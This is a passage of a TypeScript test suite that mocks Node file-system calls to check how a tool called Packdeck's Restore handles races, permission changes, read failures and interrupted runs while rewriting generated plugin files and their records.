    return (fstat as (...args: unknown[]) => unknown)(fd, ...rest);
  });
  const before = pluginTree(plugin);
  const lines = engine.restore();
  assert.ok(rewritten !== null);
  assert.ok(fs.existsSync(rewritten), "the rewritten fresh record is left");
  assert.ok(fs.readFileSync(record).equals(recordBefore), "the record is as it was");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read") && line.includes(`Packdeck left ${rewritten} as it is`)), lines.join(String.fromCharCode(10)));
});

// Source: the round 86d review of Restore's records. A record Restore cannot read back after putting it in place, for a
// reason other than what is at its name, is a failure that stops Restore with its own cause, not a changed record.
test("restore stops with the read failure when it cannot read back the record it put in place", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const rename = fs.renameSync;
  const open = fs.openSync;
  let renamed = false;
  let failed = false;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (path.resolve(String(to)) === record) renamed = true;
  });
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    if (renamed && !failed && path.resolve(String(place)) === record && typeof flags === "number" && (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR)) === 0) {
      failed = true;
      throw Object.assign(new Error("the disk could not be read"), { code: "EIO" });
    }
    return (open as (...args: unknown[]) => number)(place, flags, ...rest);
  });
  assert.throws(() => engine.restore(), (error: Error) => error.message.includes("the disk could not be read") && !error.message.includes("is not the one Restore read"));
  assert.ok(failed);
});

// Source: the round 86d review of Restore's rewrite. A fresh file rewritten with other bytes of the same length before
// Restore's handle last looks at it is not taken as the replacement: it is left as it is, named, and the file it was to
// replace is kept.
test("restore leaves a fresh file rewritten while it was written, and names it", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const open = fs.openSync;
  const fchmod = fs.fchmodSync;
  let fresh: { fd: number; place: string } | null = null;
  let rewritten: string | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (rewritten === null && fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && String(place).endsWith(".restore")) fresh = { fd, place: path.resolve(String(place)) };
    return fd;
  });
  t.mock.method(fs, "fchmodSync", (fd: number, mode: fs.Mode) => {
    if (fresh !== null && fd === fresh.fd) {
      // Once every byte is written, something else rewrites the file's first byte in place.
      const bytes = fs.readFileSync(fresh.place);
      bytes[0] = bytes[0] === 0x7b ? 0x20 : 0x7b;
      fs.writeFileSync(fresh.place, bytes);
      rewritten = fresh.place;
      fresh = null;
    }
    return fchmod(fd, mode);
  });
  const lines = engine.restore();
  assert.ok(rewritten !== null);
  const name = path.relative(plugin, rewritten).split(path.sep).join("/");
  const target = path.join(plugin, name.replace(/\.[0-9a-f]{16}\.restore$/, ""));
  const kept = fs.readFileSync(target);
  assert.ok(fs.existsSync(rewritten), "the rewritten fresh file is left");
  assert.ok(!fs.readFileSync(rewritten).equals(kept), "the file it was to replace is kept");
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match") && line.includes(`Packdeck left ${name} in it as it is, an entry it could not show to be the file it made there`)), lines.join(String.fromCharCode(10)));
});

// Source: the round 86d review of Restore's rewrite. A replacement rewritten with other bytes of the same length just as
// it takes its name is not taken as the file Restore wrote: Restore stops for that plugin and names what it had changed.
test("restore does not take a replacement rewritten as it takes its name for the one it wrote", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const rename = fs.renameSync;
  let rewritten: string | null = null;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    const where = path.resolve(String(to));
    if (rewritten === null && String(from).endsWith(".restore") && where.startsWith(plugin + path.sep)) {
      const bytes = fs.readFileSync(where);
      bytes[0] = bytes[0] === 0x7b ? 0x20 : 0x7b;
      fs.writeFileSync(where, bytes);
      rewritten = where;
    }
  });
  const lines = engine.restore();
  assert.ok(rewritten !== null);
  const name = path.relative(plugin, rewritten).split(path.sep).join("/");
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match") && line.includes(`Packdeck had already`) && line.includes(`replaced ${name}`)), lines.join(String.fromCharCode(10)));
  // The record still lists the file as either what it was or what Restore wrote, never as the rewritten file alone.
  const saved = JSON.parse(fs.readFileSync(path.join(homes.packdeck, "generated", "published", "pd-work.json"), "utf8")) as { files: [string, unknown[]][] };
  assert.equal(saved.files.find(([file]) => file === name)?.[1].length, 2, JSON.stringify(saved.files.find(([file]) => file === name)));
});

// Source: the decision to leave alone what Packdeck cannot show is its own. The permissions a replacement is held to are
// the ones Restore gave it, not its handle's last look, which would already show a change made before that look.
test("restore leaves a fresh file whose permissions changed while it was written, and names it", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const open = fs.openSync;
  const fchmod = fs.fchmodSync;
  let fresh: { fd: number; place: string } | null = null;
  let changed: string | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (changed === null && fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && String(place).endsWith(".restore")) fresh = { fd, place: path.resolve(String(place)) };
    return fd;
  });
  t.mock.method(fs, "fchmodSync", (fd: number, mode: fs.Mode) => {
    fchmod(fd, mode);
    if (fresh !== null && fd === fresh.fd) {
      // Once Restore has set its permissions, something else makes the fresh file read-only.
      fs.chmodSync(fresh.place, 0o444);
      const left = fresh.place;
      t.after(() => {
        if (fs.existsSync(left)) fs.chmodSync(left, 0o644);
      });
      changed = fresh.place;
      fresh = null;
    }
  });
  const lines = engine.restore();
  assert.ok(changed !== null);
  const name = path.relative(plugin, changed).split(path.sep).join("/");
  assert.ok(fs.existsSync(changed), "the changed fresh file is left");
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match") && line.includes(`Packdeck left ${name} in it as it is, an entry it could not show to be the file it made there`)), lines.join(String.fromCharCode(10)));
});

// Source: the decision to leave alone what Packdeck cannot show is its own. The permissions a record is held to are the
// ones its create asks for, not any look at it, which would already show a change made before that look; the change here
// comes before the first look. The restore is caught rather than left to throw, so a record taken in spite of the change shows here as preserved or not,
// not as whatever the volume does when it is moved.
test("restore leaves a fresh record whose permissions changed while it was written, and names it", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const recordBefore = fs.readFileSync(record);
  const open = fs.openSync;
  const fstat = fs.fstatSync;
  let fresh: { fd: number; place: string; looks: number } | null = null;
  let changed: string | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    if (changed === null && fresh === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && path.resolve(String(place)).startsWith(`${record}.`) && String(place).endsWith(".next")) fresh = { fd, place: path.resolve(String(place)), looks: 0 };
    return fd;
  });
  t.mock.method(fs, "fstatSync", (fd: number, ...rest: unknown[]) => {
    if (fresh !== null && fd === fresh.fd && ++fresh.looks === 1) {
      // Just before Packdeck's handle first looks at it, something else makes the fresh record read-only.
      fs.chmodSync(fresh.place, 0o444);
      const left = fresh.place;
      t.after(() => {
        if (fs.existsSync(left)) fs.chmodSync(left, 0o644);
      });
      changed = fresh.place;
      fresh = null;
    }
    return (fstat as (...args: unknown[]) => unknown)(fd, ...rest);
  });
  const before = pluginTree(plugin);
  let lines: string[] = [];
  let thrown = "";
  try {
    lines = engine.restore();
  } catch (error) {
    thrown = (error as Error).message;
  }
  assert.ok(changed !== null);
  assert.ok(fs.existsSync(changed), "the changed fresh record is left");
  assert.ok(fs.readFileSync(record).equals(recordBefore), "the record is as it was");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.equal(thrown, "", "restore refused the plugin instead of stopping");
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read") && line.includes(`Packdeck left ${changed} as it is`)), lines.join(String.fromCharCode(10)));
});

// Source: the decision to leave alone what Packdeck cannot show is its own. The fresh record is looked at again just
// before it is moved, after the read-back, so a change between the two keeps the record it was to replace.
test("restore does not put in place a fresh record rewritten after it was read back", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const published = path.join(homes.packdeck, "generated", "published");
  const record = path.join(published, "pd-work.json");
  const recordBefore = fs.readFileSync(record);
  const open = fs.openSync;
  const close = fs.closeSync;
  let reading: { fd: number; place: string } | null = null;
  let rewritten: string | null = null;
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    const where = path.resolve(String(place));
    if (rewritten === null && reading === null && typeof flags === "number" && (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR | fs.constants.O_CREAT)) === 0 && where.startsWith(`${record}.`) && where.endsWith(".next")) reading = { fd, place: where };
    return fd;
  });
  t.mock.method(fs, "closeSync", (fd: number) => {
    close(fd);
    if (reading !== null && fd === reading.fd) {
      // Once Packdeck has read the fresh record back, something else adds to it. A version is told apart by size and
      // times, and a volume's clock can keep a rewrite of the same size in one tick, so the rewrite here changes the size.
      // The handle numbers the rewrite opens may repeat the one just closed, so nothing is watched while it runs.
      const place = reading.place;
      reading = null;
      rewritten = place;
      fs.appendFileSync(place, " ");
    }
  });
  const before = pluginTree(plugin);
  const lines = engine.restore();
  assert.ok(rewritten !== null);
  assert.ok(fs.readFileSync(record).equals(recordBefore), "the record is as it was");
  assert.ok(fs.existsSync(rewritten), "the rewritten fresh record is left");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read") && line.includes(`Packdeck left ${rewritten} as it is`)), lines.join(String.fromCharCode(10)));
});

// Source: the decision to leave alone what Packdeck cannot show is its own, and to name each thing left. A refused record
// and a fresh file Restore cannot show is its own are both named, and with the record unconfirmed nothing is said of what a
// later Restore will do with them.
test("restore names both a refused record and a fresh file it left, without saying what a later Restore does", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const open = fs.openSync;
  const fstat = fs.fstatSync;
  const temps: string[] = [];
  let next: { fd: number; place: string; looks: number } | null = null;
  let rewritten: string | null = null;
  let temp: string | null = null;
  // A rewrite of the same size can fall in one tick of a volume's clock and show no new version, so each changes the size.
  const flip = (place: string) => fs.appendFileSync(place, " ");
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const fd = (open as (...args: unknown[]) => number)(place, flags, ...rest);
    const where = path.resolve(String(place));
    if (rewritten === null && next === null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0) {
      if (where.endsWith(".restore")) temps.push(where);
      // The first record saved once a fresh file is written is the one that lists it.
      if (where.startsWith(`${record}.`) && where.endsWith(".next") && temps.length > 0) {
        next = { fd, place: where, looks: 0 };
        // Something else rewrites the fresh file Restore wrote, after Restore read it back.
        temp = temps[0];
        flip(temp);
      }
    }
    return fd;
  });
  t.mock.method(fs, "fstatSync", (fd: number, ...rest: unknown[]) => {
    if (next !== null && fd === next.fd && ++next.looks === 2) {
      // And rewrites the fresh record just before Packdeck's handle takes its last look.
      const place = next.place;
      next = null;
      rewritten = place;
      flip(place);
    }
    return (fstat as (...args: unknown[]) => unknown)(fd, ...rest);
  });
  const lines = engine.restore();
  assert.ok(rewritten !== null && temp !== null);
  const name = path.relative(plugin, temp).split(path.sep).join("/");
  const line = lines.find((one) => one.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read")) ?? lines.join(String.fromCharCode(10));
  assert.ok(line.includes(`Packdeck left ${rewritten} as it is, the record it began there`), line);
  assert.ok(line.includes(`Packdeck left ${name} in it as it is, an entry it could not show to be the file it made there`), line);
  assert.ok(!line.includes("a later Restore leaves"), line);
});

// Source: the rule that a stopped Restore says only what it knows. A failure to read the record back after it took its name
// leaves a record on disk Restore cannot vouch for.
test("restore stopped by a failure to read back its record says what it changed and that the record is unconfirmed", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const rename = fs.renameSync;
  const open = fs.openSync;
  let renames = 0;
  let failed = false;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (path.resolve(String(to)) === record) renames += 1;
  });
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    // The third save is the one after the plugin's files were changed: one before the fresh files, one before the changes.
    if (renames === 3 && !failed && path.resolve(String(place)) === record && typeof flags === "number" && (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR)) === 0) {
      failed = true;
      throw Object.assign(new Error("the disk could not be read"), { code: "EIO" });
    }
    return (open as (...args: unknown[]) => number)(place, flags, ...rest);
  });
  let message = "";
  try {
    engine.restore();
  } catch (error) {
    message = (error as Error).message;
  }
  assert.ok(failed);
  assert.match(message, /the disk could not be read/);
  assert.match(message, /pd-work: Packdeck had already .* in it/);
  assert.ok(message.includes("Packdeck could not confirm that its record on disk lists those changes"), message);
  assert.ok(!message.includes("the record Packdeck last saved lists those changes"), message);
});

// Source: the choice to move the last file checks closer to replacement.
test("restore looks at nothing else between its last look at a replacement and its move", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const calls: string[] = [];
  for (const name of ["lstatSync", "statSync", "realpathSync", "openSync", "opendirSync", "readlinkSync"] as const) {
    const real = fs[name] as (...args: unknown[]) => unknown;
    t.mock.method(fs, name, (place: fs.PathLike | number, ...rest: unknown[]) => {
      if (typeof place !== "number") calls.push(`${name} ${path.resolve(String(place))}`);
      return real(place, ...rest);
    });
  }
  const rename = fs.renameSync;
  const moves: { from: string; to: string; at: number }[] = [];
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    moves.push({ from: path.resolve(String(from)), to: path.resolve(String(to)), at: calls.length });
    calls.push(`renameSync ${path.resolve(String(from))}`);
    rename(from, to);
  });
  engine.restore();
  const replacements = moves.filter((move) => move.from.endsWith(".restore") || move.to === record);
  assert.ok(replacements.some((move) => move.to === record), "the record was saved");
  assert.ok(replacements.some((move) => move.from.endsWith(".restore")), "a plugin file was replaced");
  for (const move of replacements) {
    const last = calls.lastIndexOf(`lstatSync ${move.from}`, move.at);
    assert.ok(last >= 0, move.from);
    assert.deepEqual(calls.slice(last + 1, move.at), [`lstatSync ${move.to}`], `${move.from} -> ${move.to}`);
  }
});

// Source: the round 86 review of Restore's records. A record is saved only in the folder it was read from: when that folder
// is gone before the save, Restore makes no folder in its place, leaves the plugin as it is and names it.
test("restore makes no record folder in place of the one it read its record from", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const published = path.join(homes.packdeck, "generated", "published");
  const before = pluginTree(plugin);
  const opendir = fs.opendirSync;
  let moved = false;
  t.mock.method(fs, "opendirSync", (place: fs.PathLike, ...rest: unknown[]) => {
    // Once Restore has read the record and begins to list the plugin, the record's folder is moved away.
    if (!moved && path.resolve(String(place)) === plugin) {
      moved = true;
      fs.renameSync(published, `${published}-aside`);
    }
    return (opendir as (...args: unknown[]) => fs.Dir)(place, ...rest);
  });
  const lines = engine.restore();
  assert.ok(moved);
  assert.equal(fs.existsSync(published), false, "no record folder was made in its place");
  assert.deepEqual(pluginTree(plugin), before, "the plugin was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work (Packdeck's record of the plugin it published there is not the one Restore read, or is no longer in the folder it was read from")), lines.join(String.fromCharCode(10)));
});

// Source: the round 86 review of Restore's records. A Restore stopped after it made a file at a fresh name, before it
// recorded which file, leaves that name to the next Restore, which makes one more beside it. A rewrite is begun only with
// room for both, so one entry short of that nothing is changed, and at it a Restore stopped that way is still finished by
// the next.
test("a restore stopped at the bound before it records a file it made leaves a plugin the next restore finishes", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const recordPath = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const manifest = path.join(plugin, ".codex-plugin", "plugin.json");
  const open = fs.openSync;
  // "before" stops Restore as it begins a fresh file for Codex's manifest, "after" just after it made it.
  let stop: "before" | "after" | null = "before";
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const where = path.resolve(String(place));
    if (stop !== null && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && where.startsWith(`${manifest}.`) && where.endsWith(".restore")) {
      if (stop === "after") fs.closeSync((open as (...args: unknown[]) => number)(place, flags, ...rest));
      stop = null;
      throw Object.assign(new Error("the disk is busy"), { code: "EBUSY" });
    }
    return (open as (...args: unknown[]) => number)(place, flags, ...rest);
  });
  // The first Restore takes the tool server out and stops before Codex's manifest, so only that manifest is left to rewrite.
  assert.throws(() => engine.restore(), /the disk is busy/);
  assert.equal(fs.existsSync(path.join(plugin, "codex-mcp.json")), false, "the first restore took the tool server out");
  const saved = OWNERSHIP_LIMITS.entries;
  t.after(() => {
    OWNERSHIP_LIMITS.entries = saved;
  });
  // The next record lists each file in the plugin and each folder.
  const entries = fileNumbers(plugin).size + (JSON.parse(fs.readFileSync(recordPath, "utf8")) as { dirs: unknown[] }).dirs.length;
  const before = pluginTree(plugin);
  const recordBefore = fs.readFileSync(recordPath);
  OWNERSHIP_LIMITS.entries = entries + 1;
  const refused = engine.restore();
  assert.deepEqual(pluginTree(plugin), before, "one entry short, the plugin was not changed");
  assert.ok(fs.readFileSync(recordPath).equals(recordBefore), "one entry short, the record was not changed");
  assert.ok(refused.some((line) => line.includes("pd-work (the folder at its name holds more than Packdeck checks before it changes a plugin)")), refused.join(String.fromCharCode(10)));
  OWNERSHIP_LIMITS.entries = entries + 2;
  stop = "after";
  assert.throws(() => engine.restore(), /the disk is busy/);
  const left = fs.readdirSync(path.dirname(manifest)).filter((name) => name.endsWith(".restore"));
  assert.equal(left.length, 1, "the stopped restore left the file it made");
  const finished = engine.restore();
  assert.deepEqual(finished.filter((line) => line.includes("pd-work (")), [], finished.join(String.fromCharCode(10)));
  assert.ok(finished.some((line) => line.includes(`Restore left .codex-plugin/${left[0]} as it is`)), finished.join(String.fromCharCode(10)));
  assert.equal("mcpServers" in (JSON.parse(fs.readFileSync(manifest, "utf8")) as object), false, "Codex's manifest no longer names the tool server");
});

// Source: the round 86c review of Restore's records. A Restore stopped after it recorded the file it made for Codex's
// manifest, before it put that file in place, leaves a file the next Restore removes; at the bound that leaves room for, the
// next Restore still finishes the plugin.
test("a restore stopped at the bound after it records a file it made leaves a plugin the next restore finishes", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const recordPath = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const manifest = path.join(plugin, ".codex-plugin", "plugin.json");
  const open = fs.openSync;
  const rename = fs.renameSync;
  // "open" stops Restore as it begins a fresh file for Codex's manifest, "rename" as it puts the recorded one in place.
  let stop: "open" | "rename" | null = "open";
  t.mock.method(fs, "openSync", (place: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const where = path.resolve(String(place));
    if (stop === "open" && typeof flags === "number" && (flags & fs.constants.O_CREAT) !== 0 && where.startsWith(`${manifest}.`) && where.endsWith(".restore")) {
      stop = null;
      throw Object.assign(new Error("the disk is busy"), { code: "EBUSY" });
    }
    return (open as (...args: unknown[]) => number)(place, flags, ...rest);
  });
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (stop === "rename" && path.resolve(String(to)) === manifest) {
      stop = null;
      throw Object.assign(new Error("the disk is busy"), { code: "EBUSY" });
    }
    return rename(from, to);
  });
  // The first Restore takes the tool server out and stops before Codex's manifest, so only that manifest is left to rewrite.
  assert.throws(() => engine.restore(), /the disk is busy/);
  const saved = OWNERSHIP_LIMITS.entries;
  t.after(() => {
    OWNERSHIP_LIMITS.entries = saved;
  });
  const entries = fileNumbers(plugin).size + (JSON.parse(fs.readFileSync(recordPath, "utf8")) as { dirs: unknown[] }).dirs.length;
  OWNERSHIP_LIMITS.entries = entries + 2;
  stop = "rename";
  assert.throws(() => engine.restore(), /the disk is busy/);
  const left = fs.readdirSync(path.dirname(manifest)).filter((name) => name.endsWith(".restore"));
  assert.equal(left.length, 1, "the stopped restore left the file it made");
  const recorded = (JSON.parse(fs.readFileSync(recordPath, "utf8")) as { files: [string, unknown[]][] }).files.find(([file]) => file === `.codex-plugin/${left[0]}`);
  assert.ok(recorded !== undefined && recorded[1].length === 2 && recorded[1][0] !== "maybe" && recorded[1][1] === null, `the stopped restore recorded the file it made; ${JSON.stringify(recorded)}`);
  const finished = engine.restore();
  assert.deepEqual(finished.filter((line) => line.includes("pd-work (")), [], finished.join(String.fromCharCode(10)));
  assert.deepEqual(fs.readdirSync(path.dirname(manifest)).filter((name) => name.endsWith(".restore")), [], "the next restore removed the file it recorded");
  assert.equal("mcpServers" in (JSON.parse(fs.readFileSync(manifest, "utf8")) as object), false, "Codex's manifest no longer names the tool server");
});

// Source: the round 86 review of Restore's notices. A file an earlier Restore left at a fresh name stays named when this
// Restore, or a later plugin's, fails, and a Restore stopped part way names what it had changed apart from what it had not.
test("restore still names a file it left, and what it had changed, when it or a later plugin fails", (t) => {
  const { homes, engine, notes, plugin, pack } = withRunner(t, () => {});
  engine.createProfile("Zed");
  engine.addToProfile("Zed", pack.id);
  engine.on("Zed");
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const other = path.join(path.dirname(plugin), "pd-zed");
  assert.ok(fs.existsSync(path.join(other, "codex-mcp.json")), "the second profile's plugin holds the tool server");
  // An earlier Restore was stopped after it created a file at a fresh name it had recorded, before it recorded which file.
  const record = path.join(homes.packdeck, "generated", "published", "pd-work.json");
  const leftover = "plugin.json.0123456789abcdef.restore";
  const saved = JSON.parse(fs.readFileSync(record, "utf8")) as { files: [string, unknown[]][] };
  saved.files.push([leftover, ["maybe"]]);
  fs.writeFileSync(record, JSON.stringify(saved) + "\n");
  fs.writeFileSync(path.join(plugin, leftover), "{}\n");
  const unlink = fs.unlinkSync;
  // Restore removes a plugin's files in the order the file system lists the plugin's folder, which differs from one file
  // system to another, so pd-work's Restore fails on whichever file it removes second rather than on a file named here.
  const inWork = (place: string) => place.startsWith(plugin + path.sep);
  const named = (place: string) => path.relative(plugin, place).split(path.sep).join("/");
  const removed: string[] = [];
  const refused: string[] = [];
  let fails = (place: string) => inWork(place) && removed.length === 1;
  t.mock.method(fs, "unlinkSync", (file: fs.PathLike) => {
    const place = path.resolve(String(file));
    if (fails(place)) {
      refused.push(place);
      throw Object.assign(new Error("the disk is busy"), { code: "EBUSY" });
    }
    unlink(file);
    if (inWork(place)) removed.push(place);
  });
  const failure = () => {
    try {
      engine.restore();
    } catch (error) {
      return (error as Error).message;
    }
    return "";
  };
  // pd-work's own Restore fails on a removal after it removed a file before it.
  const own = failure();
  assert.match(own, /the disk is busy/);
  assert.ok(own.includes(`Restore left ${leftover} as it is`), own);
  // What it changed is said as known, the file it failed on among what it had not yet changed, and whether a later Restore
  // can finish the plugin as not known.
  const stopped = /pd-work: Packdeck had already removed ([^;]*?) in it and had not yet changed ([^;]*); the record Packdeck last saved lists those changes, and whether a later Restore can finish the plugin is not known until that Restore checks it/.exec(own);
  assert.ok(stopped !== null, own);
  assert.equal(stopped[1], named(removed[0]));
  assert.ok(stopped[2].split(", ").includes(named(refused[0])), own);
  assert.ok(!own.includes("so a later Restore can finish it"), own);
  const parts = own.split("; ");
  assert.ok(!parts.some((part, index) => part.includes(plugin + path.sep) && /\bremove\b/.test(parts[index + 1] ?? "")), `no advice to remove what is left in the plugin Restore did not finish; ${own}`);
  // The next Restore finishes pd-work, and a failure in the later plugin pd-zed still leaves pd-work's leftover named.
  fails = (place) => place === path.join(other, "codex-mcp.json");
  const later = failure();
  assert.match(later, /the disk is busy/);
  assert.ok(later.includes(`Packdeck's generated plugin pd-work: Restore left ${leftover} as it is`), later);
  assert.equal(fs.existsSync(refused[0]), false, "the next restore finished pd-work");
  assert.ok(fs.existsSync(path.join(plugin, leftover)));
});

// Source: the round 85 review of the audit's spelling. A plugin Restore left because it could not verify it is named
// without advice to remove it, also when Packdeck's home is given in a spelling other than the one it resolves to.
test("restore gives no advice to remove a plugin it left when its home is spelled in other letter case", (t) => {
  if (process.platform !== "win32") {
    t.skip("only a volume that treats letter case as the same name gives a home two spellings");
    return;
  }
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
  const root = path.dirname(homes.packdeck).toUpperCase();
  const upper = defaultHomes(root);
  const other = openEngine({ home: upper.packdeck, homes: upper, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
  const lines = other.restore();
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name does not match Packdeck's record")), lines.join(String.fromCharCode(10)));
  assert.ok(lines.some((line) => line.toLowerCase().includes(path.join(plugin, "codex-mcp.json").toLowerCase())), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.toLowerCase().includes(plugin.toLowerCase()) && /\bremove\b/.test(line)), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's route order. Restore's rewrite of a plugin is replayed against the route decisions it is
// given, refusing each of its checks in turn, alone and for the rest of the run: every read and change of the plugin and of
// Packdeck's record follows an accepted check, nothing follows a lasting refusal, and the next Restore, unrefused, finishes
// the plugin as the healthy run does. Each run starts from a plugin published afresh, with its own record.
test("restore reads and changes a plugin only after an accepted route check, and a restore refused at any check can be finished", (t) => {
  const kinds: Record<string, "read" | "change"> = { readFileSync: "read", opendirSync: "read", readdirSync: "read", mkdirSync: "change", writeFileSync: "change", rmSync: "change", rmdirSync: "change", unlinkSync: "change", renameSync: "change", chmodSync: "change" };
  // The route trace is the only history needed. A mock would additionally retain
  // every call, buffer and stack across all the simulated refusals.
  const methods = fs as unknown as Record<string, (...args: unknown[]) => unknown>;
  const originals = Object.fromEntries([...Object.keys(kinds), "openSync", "readSync"].map((name) => [name, methods[name]]));
  // Restore fs before the fixture cleanup, even if that cleanup fails.
  t.after(() => { Object.assign(fs, originals); });

  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.dirname(plugin);
  const published = path.join(homes.packdeck, "generated", "published");
  const within = [plugin, published];
  const inside = (place: string) => within.some((root) => place === root || place.startsWith(root + path.sep));
  let trace: RouteEvent[] | null = null;
  // Only Restore's own call is an effect: Node's helpers open files through fs.openSync too.
  let depth = 0;
  const recorded = <T>(op: "read" | "change", files: unknown[], call: () => T): T => {
    if (trace && depth === 0) {
      const places = files.filter((file) => typeof file === "string" || file instanceof URL).map((file) => path.resolve(String(file)));
      if (places.some(inside)) trace.push({ op, places });
    }
    depth += 1;
    try {
      return call();
    } finally {
      depth -= 1;
    }
  };
  for (const [name, op] of Object.entries(kinds)) {
    const original = methods[name];
    methods[name] = (...args: unknown[]) => recorded(op, name === "renameSync" ? [args[0], args[1]] : [args[0]], () => original(...args));
  }
  const open = fs.openSync;
  // Each handle Restore opened itself for reading in the plugin or its record, until its first read is recorded.
  const handles = new Map<number, string>();
  fs.openSync = ((file: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const writes = typeof flags === "number" ? (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR | fs.constants.O_CREAT)) !== 0 : flags !== undefined && flags !== "r";
    const own = trace !== null && depth === 0;
    const fd = recorded(writes ? "change" : "read", [file], () => (open as (...args: unknown[]) => number)(file, flags, ...rest));
    const place = path.resolve(String(file));
    if (own && !writes && inside(place)) handles.set(fd, place);
    else handles.delete(fd);
    return fd;
  }) as typeof fs.openSync;
  // The first bytes read from such a handle are their own read, after the check that follows the open.
  const readSync = fs.readSync;
  fs.readSync = ((fd: number, ...rest: unknown[]) => {
    const place = handles.get(fd);
    if (place !== undefined && trace && depth === 0) {
      handles.delete(fd);
      trace.push({ op: "read", places: [place], handle: true });
    }
    return (readSync as (...args: unknown[]) => number)(fd, ...rest);
  }) as typeof fs.readSync;
  const lstat = fs.lstatSync;
  const approvals = loadApprovals(homes.packdeck);
  // Only the source pack is immutable. Keep its parsed parts across refusals,
  // never the generated plugin, its publication record or any route observation.
  const inventory: Inventory = new Map();
  // refused(index) says whether the index-th route check of the run is refused; fresh publishes the plugin again first.
  const runWith = (refused: (index: number) => boolean, fresh: boolean) => {
    if (fresh) writeProfilePlugins(homes.packdeck, approvals, inventory);
    const events: RouteEvent[] = [];
    const skipped: string[] = [];
    let checks = 0;
